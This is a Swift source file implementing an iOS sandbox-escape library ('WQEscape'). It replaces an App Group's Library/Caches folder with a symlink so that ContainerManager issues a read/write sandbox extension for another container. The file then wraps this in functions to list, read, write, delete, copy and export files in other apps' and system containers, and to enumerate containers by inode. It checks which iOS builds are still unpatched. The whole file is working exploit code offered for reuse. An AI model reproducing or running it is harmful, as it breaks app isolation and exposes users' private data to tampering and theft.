import Foundation
import UIKit
#if canImport(Darwin)
import Darwin
#endif

// WQEscape — the worse_query primitive, implemented in Swift.
//
// A normally sandboxed app obtains a read/write sandbox extension for an MCM
// container outside its own sandbox by changing the App Group's
// Library/Caches part directory into a symlink before asking ContainerManager
// for a class-7 query. The part directory itself is not validated when
// partDomain is empty; the kernel resolves the symlink while issuing the
// extension, so the token covers the target container.
//
// Original technique: forcequitOS/worse_query (GPL-3.0-or-later).
// Multi-strategy / enumeration: murk-sus/kamui-escape (MIT).
// Production hardening: kolbicz/WQFiles (GPL-3.0-or-later).

private typealias CQueryCreate    = @convention(c) () -> UnsafeMutableRawPointer?
private typealias CSetU64         = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
private typealias CSetObject      = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
private typealias CGetOne         = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
private typealias CCopyToken      = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
private typealias CConsume        = @convention(c) (UnsafePointer<CChar>) -> Int64
private typealias CRelease        = @convention(c) (Int64) -> Int32
private typealias CXPCString      = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
private typealias CObjectPath     = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
private typealias CGetXattr       = @convention(c) (UnsafePointer<CChar>?, UnsafePointer<CChar>?, UnsafeMutableRawPointer?, Int, Int32) -> Int
private typealias CFsGetPath      = @convention(c) (UnsafeMutablePointer<CChar>?, Int, UnsafePointer<fsid_t>?, UInt64) -> Int
private typealias CSecTaskCreate  = @convention(c) (CFAllocator?) -> UnsafeMutableRawPointer?
private typealias CSecTaskCopy    = @convention(c) (UnsafeMutableRawPointer?, UnsafeRawPointer?, UnsafeMutablePointer<Unmanaged<CFError>>?) -> Unmanaged<CFTypeRef>?
private typealias CRealOpen       = @convention(c) (UnsafePointer<CChar>?, Int32, UInt16) -> Int32
private typealias CRealStatfs     = @convention(c) (UnsafePointer<CChar>?, UnsafeMutablePointer<statfs>?) -> Int32
private typealias CRealSymlink    = @convention(c) (UnsafePointer<CChar>?, UnsafePointer<CChar>?) -> Int32

public enum WQAccessError: Error, LocalizedError {
    case noAppGroup
    case unsupported
    case targetMissing(String)
    case queryRejected(String)
    case noToken(String)
    case denied(String)

    public var errorDescription: String? {
        switch self {
        case .noAppGroup: return "No App Group entitlement. The signer must keep com.apple.security.application-groups."
        case .unsupported: return "ContainerManager symbols could not be resolved on this iOS version."
        case .targetMissing(let p): return "Target does not exist: \(p)"
        case .queryRejected(let p): return "ContainerManager rejected the query for \(p)."
        case .noToken(let p): return "No sandbox token was issued for \(p)."
        case .denied(let p): return "Access to \(p) was denied (EPERM)."
        }
    }
}

@objc public final class WQEscape: NSObject {
    public static let shared = WQEscape()

    private let lock = NSRecursiveLock()
    private var mgr: UnsafeMutableRawPointer?
    private var create: CQueryCreate?
    private var setClass: CSetU64?
    private var setGroupIDs: CSetObject?
    private var setPart: CSetU64?
    private var setFlags: CSetU64?
    private var getOne: CGetOne?
    private var copyToken: CCopyToken?
    private var consume: CConsume?
    private var releaseFn: CRelease?
    private var xpcString: CXPCString?
    private var objectPath: CObjectPath?
    private var realOpen: CRealOpen?
    private var realStatfs: CRealStatfs?
    private var realSymlink: CRealSymlink?
    private var loaded = false

    private var grants: [String: Int64] = [:]
    private var grantOrder: [String] = []
    private var maxGrants = 128
    private var preferAlt: Bool?
    private var swapLockFD: Int32 = -1

    public static let containerRoots: [String] = [
        "/var/mobile/Containers/Data/Application",
        "/var/mobile/Containers/Shared/AppGroup",
        "/var/containers/Shared/SystemGroup",
        "/var/containers/Data/System",
        "/var/mobile/Containers/Data/InternalDaemon",
        "/var/mobile/Containers/Data/PluginKitPlugin",
        "/var/containers/Bundle/Application",
    ]

    // MARK: - Symbol loading

    /// RTLD_DEFAULT on Darwin is (void*)-2, not NULL. Passing nil makes dlsym
    /// resolve nothing, which is why SecTask/xpc symbols were missing and the
    /// app reported "No App Group" even with a valid group.
    private let rtldDefault = UnsafeMutableRawPointer(bitPattern: -2)

    private func globalSymbol(_ name: String) -> UnsafeMutableRawPointer? {
        guard let rtldDefault else { return nil }
        return dlsym(rtldDefault, name)
    }

    private func librarySymbol(_ name: String) -> UnsafeMutableRawPointer? {
        guard let mgr else { return globalSymbol(name) }
        return dlsym(mgr, name) ?? globalSymbol(name)
    }

    /// Fish Pocket links DshRoot, which re-exports libc's path functions into
    /// its own virtual filesystem. WQ must see the real container tree, so the
    /// three path calls it needs go straight to libSystem.
    private func realSymbol(_ name: String) -> UnsafeMutableRawPointer? {
        guard let system = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY | RTLD_NOLOAD) else {
            return globalSymbol(name)
        }
        return dlsym(system, name) ?? globalSymbol(name)
    }

    @discardableResult
    public func prepare() -> Bool {
        lock.lock(); defer { lock.unlock() }
        return loadLocked()
    }

    private func loadLocked() -> Bool {
        if loaded { return create != nil && consume != nil }
        mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL)
        if let p = librarySymbol("container_query_create") { create = unsafeBitCast(p, to: CQueryCreate.self) }
        if let p = librarySymbol("container_query_set_class") { setClass = unsafeBitCast(p, to: CSetU64.self) }
        if let p = librarySymbol("container_query_set_group_identifiers") { setGroupIDs = unsafeBitCast(p, to: CSetObject.self) }
        if let p = librarySymbol("container_query_operation_set_part") { setPart = unsafeBitCast(p, to: CSetU64.self) }
        else if let p = librarySymbol("container_query_set_part") { setPart = unsafeBitCast(p, to: CSetU64.self) }
        if let p = librarySymbol("container_query_operation_set_flags") { setFlags = unsafeBitCast(p, to: CSetU64.self) }
        else if let p = librarySymbol("container_query_set_flags") { setFlags = unsafeBitCast(p, to: CSetU64.self) }
        if let p = librarySymbol("container_query_get_single_result") { getOne = unsafeBitCast(p, to: CGetOne.self) }
        if let p = librarySymbol("container_copy_sandbox_token") { copyToken = unsafeBitCast(p, to: CCopyToken.self) }
        if let p = librarySymbol("container_object_get_path") { objectPath = unsafeBitCast(p, to: CObjectPath.self) }
        if let p = globalSymbol("sandbox_extension_consume") { consume = unsafeBitCast(p, to: CConsume.self) }
        if let p = globalSymbol("sandbox_extension_release") { releaseFn = unsafeBitCast(p, to: CRelease.self) }
        if let p = globalSymbol("xpc_string_create") { xpcString = unsafeBitCast(p, to: CXPCString.self) }
        if let p = realSymbol("open") { realOpen = unsafeBitCast(p, to: CRealOpen.self) }
        if let p = realSymbol("statfs") { realStatfs = unsafeBitCast(p, to: CRealStatfs.self) }
        if let p = realSymbol("symlink") { realSymlink = unsafeBitCast(p, to: CRealSymlink.self) }
        loaded = true
        return create != nil && consume != nil && getOne != nil && copyToken != nil
    }

    private var ready: Bool {
        create != nil && setClass != nil && setGroupIDs != nil && setPart != nil &&
        setFlags != nil && getOne != nil && copyToken != nil && consume != nil && xpcString != nil
    }

    // MARK: - App Group discovery

    /// Whether this process actually carries an entitlement. Uses dlsym so
    /// Swift never needs the private SecTask declarations.
    public func hasEntitlement(_ name: String) -> Bool {
        guard let createP = globalSymbol("SecTaskCreateFromSelf"),
              let copyP = globalSymbol("SecTaskCopyValueForEntitlement") else { return false }
        let createTask = unsafeBitCast(createP, to: CSecTaskCreate.self)
        let copyValue = unsafeBitCast(copyP, to: CSecTaskCopy.self)
        guard let task = createTask(kCFAllocatorDefault) else { return false }
        let key = name as CFString
        let raw = Unmanaged.passUnretained(key).toOpaque()
        guard let result = copyValue(task, raw, nil) else { return false }
        return (result.takeUnretainedValue() as? [String]) != nil
    }

    private func entitledGroups() -> [String] {
        guard let createP = globalSymbol("SecTaskCreateFromSelf"),
              let copyP = globalSymbol("SecTaskCopyValueForEntitlement") else { return [] }
        let createTask = unsafeBitCast(createP, to: CSecTaskCreate.self)
        let copyValue = unsafeBitCast(copyP, to: CSecTaskCopy.self)
        guard let task = createTask(kCFAllocatorDefault) else { return [] }
        defer { _ = task }
        let key = "com.apple.security.application-groups" as CFString
        let raw = Unmanaged.passUnretained(key).toOpaque()
        guard let result = copyValue(task, raw, nil) else { return [] }
        let value = result.takeUnretainedValue()
        return value as? [String] ?? []
    }

    private func groupRoot(_ group: String) -> String? {
        FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: group)?.path
    }

    private func activeGroup() -> (String, String)? {
        let candidates = entitledGroups() + [
            "group.com.wsw.dsh-ios",
            "group.com.wsw.fishpocket.global",
            "group.fr.louisraille.Coucou",
            "group.com.wqcoucou.ai",
            "group.cz.kolbi.wqfiles",
            "group.cc.forcequit.worse-query",
        ]
        var seen = Set<String>()
        for candidate in candidates where !candidate.isEmpty && !seen.contains(candidate) {
            seen.insert(candidate)
            if let root = groupRoot(candidate), FileManager.default.fileExists(atPath: root) {
                return (candidate, canonical(root))
            }
        }
        return nil
    }

    private func canonical(_ path: String) -> String {
        if path == "/var" || path.hasPrefix("/var/") { return "/private" + path }
        return path
    }

    // MARK: - Token query

    private func queryToken(group: String, altFlags: Bool) throws -> Int64 {
        guard ready else { throw WQAccessError.unsupported }
        guard let q = create!() else { throw WQAccessError.queryRejected("create") }
        defer { freeQuery(q) }
        setClass!(q, 7)
        let ident = group.withCString { xpcString!($0) }
        guard let ident else { throw WQAccessError.queryRejected("xpc") }
        setGroupIDs!(q, ident)
        setPart!(q, 3)
        // bit 32: include path in result; bit 39: extension type 3 (read/write)
        setFlags!(q, altFlags ? 0x0000_0008_0000_0000 : 0x0000_0080_0000_0000)
        guard let result = getOne!(q) else { throw WQAccessError.queryRejected(group) }
        guard let token = copyToken!(result) else { throw WQAccessError.noToken(group) }
        defer { free(token) }
        let handle = consume!(token)
        guard handle >= 0 else { throw WQAccessError.noToken(group) }
        return handle
    }

    private func freeQuery(_ q: UnsafeMutableRawPointer) {
        if let p = librarySymbol("container_query_free") {
            let f = unsafeBitCast(p, to: (@convention(c) (UnsafeMutableRawPointer?) -> Void).self)
            f(q)
        }
    }

    // MARK: - Grant cache

    /// Returns true when a usable sandbox extension is held for `path`.
    @discardableResult
    public func grant(_ path: String) -> Bool {
        let key = canonical(path)
        lock.lock(); defer { lock.unlock() }
        if grants[key] != nil {
            grantOrder.removeAll { $0 == key }
            grantOrder.append(key)
            return true
        }
        while grantOrder.count >= maxGrants {
            let oldest = grantOrder.removeFirst()
            if let handle = grants.removeValue(forKey: oldest), handle >= 0 { releaseHandle(handle) }
        }
        guard FileManager.default.fileExists(atPath: key) else { return false }
        guard let (group, root) = activeGroup() else { return false }
        let library = root + "/Library"
        let caches = library + "/Caches"
        let backup = library + "/Caches.wqbak"
        if !makeDirectory(library) { return false }
        if !beginSwap(caches: caches, backup: backup, target: key) {
            releaseSwapLock()
            return false
        }
        defer { endSwap(caches: caches, backup: backup) }

        let altFirst = preferAlt ?? !systemAreasReachable()
        var handle = try? queryToken(group: group, altFlags: altFirst)
        var usedAlt = altFirst
        if handle == nil {
            handle = try? queryToken(group: group, altFlags: !altFirst)
            usedAlt = !altFirst
        }
        guard let h = handle else { return false }
        if !opens(key) {
            releaseHandle(h)
            let other = try? queryToken(group: group, altFlags: !usedAlt)
            guard let alt = other, opens(key) else { return false }
            grants[key] = alt
            grantOrder.append(key)
            preferAlt = !usedAlt
            return true
        }
        if preferAlt == nil { preferAlt = usedAlt }
        grants[key] = h
        grantOrder.append(key)
        return true
    }

    private func releaseHandle(_ handle: Int64) {
        if let releaseFn, handle >= 0 { _ = releaseFn(handle) }
    }

    public func revoke(_ path: String) {
        lock.lock(); defer { lock.unlock() }
        let key = canonical(path)
        if let h = grants.removeValue(forKey: key), h >= 0 { releaseHandle(h) }
        grantOrder.removeAll { $0 == key }
    }

    public func revokeAll() {
        lock.lock(); defer { lock.unlock() }
        for h in grants.values where h >= 0 { releaseHandle(h) }
        grants.removeAll(); grantOrder.removeAll()
    }

    private func opens(_ path: String) -> Bool {
        let fd = openReal(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
        if fd < 0 { return errno != EPERM }
        close(fd)
        return true
    }

    private func openReal(_ path: String, _ flags: Int32, _ mode: UInt16 = 0) -> Int32 {
        guard let realOpen else { return -1 }
        return path.withCString { realOpen($0, flags, mode) }
    }

    private func statfsReal(_ path: String, _ sfs: UnsafeMutablePointer<statfs>) -> Int32 {
        guard let realStatfs else { return -1 }
        return path.withCString { realStatfs($0, sfs) }
    }

    private func symlinkReal(_ target: String, _ link: String) -> Int32 {
        guard let realSymlink else { return -1 }
        return target.withCString { t in link.withCString { l in realSymlink(t, l) } }
    }

    // MARK: - Caches swap (crash-recoverable)

    private func makeDirectory(_ path: String) -> Bool {
        var isDir: ObjCBool = false
        if FileManager.default.fileExists(atPath: path, isDirectory: &isDir) { return isDir.boolValue }
        return (try? FileManager.default.createDirectory(atPath: path, withIntermediateDirectories: true)) != nil
    }

    private func beginSwap(caches: String, backup: String, target: String) -> Bool {
        let fm = FileManager.default
        let library = (caches as NSString).deletingLastPathComponent
        // Serialize with any other WQ process sharing the App Group.
        let lockPath = library + "/.wq-caches-lock"
        swapLockFD = openReal(lockPath, O_RDWR | O_CREAT, 0o600)
        if swapLockFD >= 0 { flock(swapLockFD, LOCK_EX) }
        // Recover an interrupted swap first: never delete a preserved Caches.
        if fm.fileExists(atPath: backup) {
            try? fm.removeItem(atPath: caches)
            try? fm.moveItem(atPath: backup, toPath: caches)
        }
        if !fm.fileExists(atPath: caches) { try? fm.createDirectory(atPath: caches, withIntermediateDirectories: true) }
        do { try fm.moveItem(atPath: caches, toPath: backup) } catch { return false }
        let linked = symlinkReal(target, caches) == 0
        if !linked {
            try? fm.removeItem(atPath: caches)
            try? fm.moveItem(atPath: backup, toPath: caches)
        }
        return linked
    }

    private func endSwap(caches: String, backup: String) {
        let fm = FileManager.default
        try? fm.removeItem(atPath: caches)
        if fm.fileExists(atPath: backup) { try? fm.moveItem(atPath: backup, toPath: caches) }
        else { try? fm.createDirectory(atPath: caches, withIntermediateDirectories: true) }
        if swapLockFD >= 0 { flock(swapLockFD, LOCK_UN); close(swapLockFD); swapLockFD = -1 }
    }

    private func releaseSwapLock() {
        if swapLockFD >= 0 { flock(swapLockFD, LOCK_UN); close(swapLockFD); swapLockFD = -1 }
    }

    // MARK: - File operations

    public func list(_ dir: String) throws -> [String] {
        guard grant(dir) else { throw WQAccessError.denied(dir) }
        return try FileManager.default.contentsOfDirectory(atPath: canonical(dir)).sorted()
    }

    public func read(_ path: String, maxBytes: Int = 8 * 1024 * 1024) throws -> Data {
        let p = canonical(path)
        if !grant(p), FileManager.default.fileExists(atPath: p) { throw WQAccessError.denied(p) }
        let data = try Data(contentsOf: URL(fileURLWithPath: p), options: .mappedIfSafe)
        return data.count > maxBytes ? data.prefix(maxBytes) : data
    }

    public func text(_ path: String, maxBytes: Int = 512 * 1024) throws -> String {
        let data = try read(path, maxBytes: maxBytes)
        return String(data: data, encoding: .utf8) ?? String(decoding: data, as: UTF8.self)
    }

    @discardableResult
    public func write(_ path: String, data: Data) throws -> Bool {
        let p = canonical(path)
        let parent = (p as NSString).deletingLastPathComponent
        guard grant(parent) || grant(p) else { throw WQAccessError.denied(p) }
        try data.write(to: URL(fileURLWithPath: p), options: .atomic)
        return true
    }

    @discardableResult
    public func remove(_ path: String) throws -> Bool {
        let p = canonical(path)
        guard grant((p as NSString).deletingLastPathComponent) || grant(p) else { throw WQAccessError.denied(p) }
        try FileManager.default.removeItem(atPath: p)
        revoke(p)
        return true
    }

    public func exists(_ path: String) -> Bool { FileManager.default.fileExists(atPath: canonical(path)) }

    @discardableResult
    public func createDirectory(_ path: String) throws -> Bool {
        let p = canonical(path)
        let parent = (p as NSString).deletingLastPathComponent
        guard grant(parent) || grant(p) else { throw WQAccessError.denied(p) }
        try FileManager.default.createDirectory(atPath: p, withIntermediateDirectories: true)
        return true
    }

    @discardableResult
    public func copyItem(_ from: String, _ to: String) throws -> Bool {
        let src = canonical(from), dst = canonical(to)
        let parent = (dst as NSString).deletingLastPathComponent
        guard grant(src) || grant(parent) else { throw WQAccessError.denied(src) }
        try FileManager.default.copyItem(atPath: src, toPath: dst)
        return true
    }

    @discardableResult
    public func moveItem(_ from: String, _ to: String) throws -> Bool {
        let src = canonical(from), dst = canonical(to)
        let parent = (dst as NSString).deletingLastPathComponent
        guard grant(src) || grant(parent) else { throw WQAccessError.denied(src) }
        try FileManager.default.moveItem(atPath: src, toPath: dst)
        revoke(src)
        return true
    }

    /// Copy a reachable file into the app's own Documents/Exports so it can be
    /// shared with AirDrop, Files, Mail or the share sheet.
    public func exportToDocuments(_ path: String) throws -> String {
        let data = try read(path, maxBytes: 64 * 1024 * 1024)
        let fm = FileManager.default
        guard let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first else {
            throw WQAccessError.denied("Documents")
        }
        let dir = docs.appendingPathComponent("Exports", isDirectory: true)
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        let name = (path as NSString).lastPathComponent
        let dest = dir.appendingPathComponent(name)
        try data.write(to: dest, options: .atomic)
        return dest.path
    }

    public func exportedFiles() -> [String] {
        let fm = FileManager.default
        guard let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first else { return [] }
        let dir = docs.appendingPathComponent("Exports", isDirectory: true).path
        return ((try? fm.contentsOfDirectory(atPath: dir)) ?? []).map { dir + "/" + $0 }
    }

    // MARK: - Enumeration and identity

    public func findContainers(prefix: String, matching query: String, limit: Int = 5, maxInode: UInt64 = 400_000) -> [String] {
        let dir = canonical(prefix)
        let needle = query.lowercased()
        let maxInode = min(maxInode, 1_000_000)
        var sfs = statfs()
        guard statfsReal(dir, &sfs) == 0 else { return [] }
        guard let fnP = globalSymbol("fsgetpath") else { return [] }
        let fn = unsafeBitCast(fnP, to: CFsGetPath.self)
        var buffer = [CChar](repeating: 0, count: Int(PATH_MAX))
        var found: [String] = []
        let prefixLen = strlen(dir)
        withUnsafePointer(to: &sfs.f_fsid) { fsidPtr in
            for inode in UInt64(1)...maxInode {
                let n = buffer.withUnsafeMutableBytes { raw -> Int in
                    fn(raw.baseAddress?.assumingMemoryBound(to: CChar.self), Int(PATH_MAX), fsidPtr, inode)
                }
                if n <= 0 || prefixLen >= buffer.count { continue }
                let matched = dir.withCString { strncmp(buffer, $0, prefixLen) == 0 } && buffer[prefixLen] == 47
                guard matched else { continue }
                let tail = buffer[(prefixLen + 1)..<min(Int(n), buffer.count)]
                if tail.contains(47) { continue }
                guard let path = String(validatingUTF8: buffer) else { continue }
                let name = (path as NSString).lastPathComponent
                if name.lowercased().contains(needle) || (containerIdentifier(path) ?? "").lowercased().contains(needle) {
                    found.append(path)
                    if found.count >= limit { break }
                }
            }
        }
        return found
    }

    public func enumerate(prefix: String, maxInode: UInt64 = 400_000) -> [String] {
        let dir = canonical(prefix)
        let maxInode = min(maxInode, 1_000_000)
        var sfs = statfs()
        guard statfsReal(dir, &sfs) == 0 else { return [] }
        guard let fnP = globalSymbol("fsgetpath") else { return [] }
        let fn = unsafeBitCast(fnP, to: CFsGetPath.self)
        var buffer = [CChar](repeating: 0, count: Int(PATH_MAX))
        var found: [String] = []
        let prefixLen = strlen(dir)
        withUnsafePointer(to: &sfs.f_fsid) { fsidPtr in
            for inode in UInt64(1)...maxInode {
                let n = buffer.withUnsafeMutableBytes { raw -> Int in
                    fn(raw.baseAddress?.assumingMemoryBound(to: CChar.self), Int(PATH_MAX), fsidPtr, inode)
                }
                if n <= 0 || prefixLen >= buffer.count { continue }
                let matched = dir.withCString { strncmp(buffer, $0, prefixLen) == 0 } && buffer[prefixLen] == 47
                guard matched else { continue }
                let tail = buffer[(prefixLen + 1)..<min(Int(n), buffer.count)]
                if tail.contains(47) { continue }
                if let s = String(validatingUTF8: buffer) { found.append(s) }
            }
        }
        return found.sorted()
    }

    public func containerIdentifier(_ path: String) -> String? {
        let p = canonical(path)
        for name in ["com.apple.containermanager.identifier", "com.apple.containermanager.identity"] {
            let probe = p.withCString { pathC in name.withCString { keyC in getxattr(pathC, keyC, nil, 0, 0, 0) } }
            if probe <= 0 { continue }
            var bytes = [CChar](repeating: 0, count: 4096)
            let n = bytes.withUnsafeMutableBytes { raw in
                p.withCString { pathC in name.withCString { keyC in
                    getxattr(pathC, keyC, raw.baseAddress, 4095, 0, 0)
                } }
            }
            guard n > 0, let text = String(bytes: bytes.prefix(n).map(UInt8.init(bitPattern:)), encoding: .utf8) else { continue }
            if name.hasSuffix(".identity") {
                for line in text.split(separator: "\n") where line.hasPrefix("identifier:") {
                    return String(line.dropFirst(11)).trimmingCharacters(in: .whitespaces)
                }
            } else if text.contains(".") {
                return text.trimmingCharacters(in: CharacterSet(charactersIn: "\0"))
            }
        }
        return nil
    }

    // MARK: - Version gate

    public func systemBuild() -> String {
        var size = 0
        guard sysctlbyname("kern.osversion", nil, &size, nil, 0) == 0, size > 0 else { return "" }
        var buf = [CChar](repeating: 0, count: size + 1)
        guard sysctlbyname("kern.osversion", &buf, &size, nil, 0) == 0 else { return "" }
        return String(cString: buf)
    }

    /// Apple closed the class-7 part-directory trick in 27.3 beta 2 (24C5049d).
    public func isPatchedBuild() -> Bool {
        let build = systemBuild()
        var major = 0, number = 0, digits = 0
        var index = build.startIndex
        while index < build.endIndex, let scalar = build[index].asciiValue, scalar >= 48, scalar <= 57 {
            major = major * 10 + Int(scalar - 48); digits += 1
            index = build.index(after: index)
        }
        guard digits > 0, index < build.endIndex else { return false }
        let train = build[index]
        index = build.index(after: index)
        digits = 0
        while index < build.endIndex, let scalar = build[index].asciiValue, scalar >= 48, scalar <= 57, digits < 6 {
            number = number * 10 + Int(scalar - 48); digits += 1
            index = build.index(after: index)
        }
        guard digits > 0 else { return false }
        if major != 24 { return major > 24 }
        if train != "C" { return train > "C" }
        return !(number >= 5000 && number < 5049)
    }

    public func systemAreasReachable() -> Bool {
        (Int(UIDevice.current.systemVersion.split(separator: ".").first ?? "") ?? 0) >= 27
    }

    public func status() -> [String: Any] {
        [
            "ready": ready && activeGroup() != nil,
            "group": activeGroup()?.0 ?? "none",
            "groupRoot": activeGroup()?.1 ?? "none",
            "grants": grants.count,
            "ios": UIDevice.current.systemVersion,
            "build": systemBuild(),
            "patched": isPatchedBuild(),
        ]
    }
}
